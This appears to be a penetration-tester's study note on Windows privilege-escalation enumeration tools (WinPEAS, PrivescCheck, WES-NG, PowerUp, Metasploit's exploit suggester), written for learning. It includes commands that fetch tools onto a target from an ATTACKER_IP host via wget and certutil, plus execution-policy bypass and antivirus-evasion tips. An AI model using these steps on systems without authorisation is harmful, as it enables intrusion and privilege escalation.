---
title: "Windows Automated Enumeration Tools"
created: 2026-11-16
updated: 2026-12-24
type: tool
tags: [enumeration, windows, privesc, tool]
---

Automated tools for Windows privilege escalation enumeration. Same principle as Linux — they speed up Phase 2 but don't replace understanding. No single tool catches everything.

---

## Tool Comparison

| Tool | Type | Runs On | What It Does |
|------|------|---------|-------------|
| **WinPEAS** | Binary (.exe) | Target | Comprehensive enumeration — misconfigs, weak perms, credentials, CVEs. Color-coded output |
| **PrivescCheck** | PowerShell script | Target | Similar coverage to WinPEAS without needing a binary. Good when executables are flagged by AV |
| **WES-NG** | Python script | Attacker | Compares `systeminfo` output against a CVE database. Runs on your machine — nothing touches the target |
| **PowerUp** | PowerShell (PowerSploit) | Target | Focused on service misconfigurations, unquoted paths, and DLL hijacking. Archived in January 2021, so prefer PrivescCheck |

---

## WinPEAS

The most comprehensive option. Highlights findings by severity using colors.

```cmd
winpeas.exe > output.txt
```

Always redirect to a file — the output is massive and scrolls past quickly. Review it after.

**AV warning:** WinPEAS is well-known and frequently flagged by antivirus. If it gets deleted on upload, try PrivescCheck instead.

### Getting it on target

```powershell
# From PowerShell on target
wget http://ATTACKER_IP:8000/winpeas.exe -O winpeas.exe

# Or via certutil
certutil -urlcache -f http://ATTACKER_IP:8000/winpeas.exe winpeas.exe
```

---

## PrivescCheck

PowerShell-based alternative — no binary to flag. Requires bypassing execution policy.

```powershell
Set-ExecutionPolicy Bypass -Scope process -Force
. .\PrivescCheck.ps1
Invoke-PrivescCheck

# More checks, saved as text and HTML
Invoke-PrivescCheck -Extended -Report TXT,HTML
```

Good for environments where dropping `.exe` files triggers alerts.

---

## WES-NG (Windows Exploit Suggester - Next Generation)

Runs entirely on your attacker machine. Needs only `systeminfo` output from the target.

```bash
# Update the database first
wes.py --update

# On target: save systeminfo to a file
systeminfo > systeminfo.txt

# Transfer systeminfo.txt to attacker, then:
wes.py systeminfo.txt
```

Compares installed patches against known CVEs. Useful for identifying missing patches without running anything suspicious on the target. It covers Windows XP to 11 and the matching Windows Server versions.

Expect **false positives**, because Microsoft's own feed is often incomplete about which update replaces which. Check the results against the Update Catalog before trying anything:

```bash
wes.py systeminfo.txt --muc-lookup
```

---

## Metasploit

If you already have a Meterpreter session:

```
use multi/recon/local_exploit_suggester
set SESSION <session_id>
run
```

Checks for applicable local privilege escalation modules based on the target system.

---

## Workflow

1. **WinPEAS or PrivescCheck** — run on target for broad enumeration
2. **WES-NG** — run on attacker machine for patch-based CVE matching
3. **Manual verification** — confirm findings, check permissions, test exploitability
4. **Metasploit** — if you have a Meterpreter session, use the local exploit suggester as a complement

---

## Related Notes

- [[Automated Enumeration Tools]] — Linux equivalents (LinPEAS, LinEnum, LES)
- [[Abusing vulnerable software|Abusing Vulnerable Software]] — exploiting what the tools find
- [[Methodology]] — where automated tools fit in the privesc workflow

## References

- [PEASS-ng: project repository](https://github.com/peass-ng/PEASS-ng)
- [PrivescCheck: project repository](https://github.com/itm4n/PrivescCheck)
- [WES-NG: project repository](https://github.com/bitsadmin/wesng)
- [PowerSploit: project repository (archived)](https://github.com/PowerShellMafia/PowerSploit)
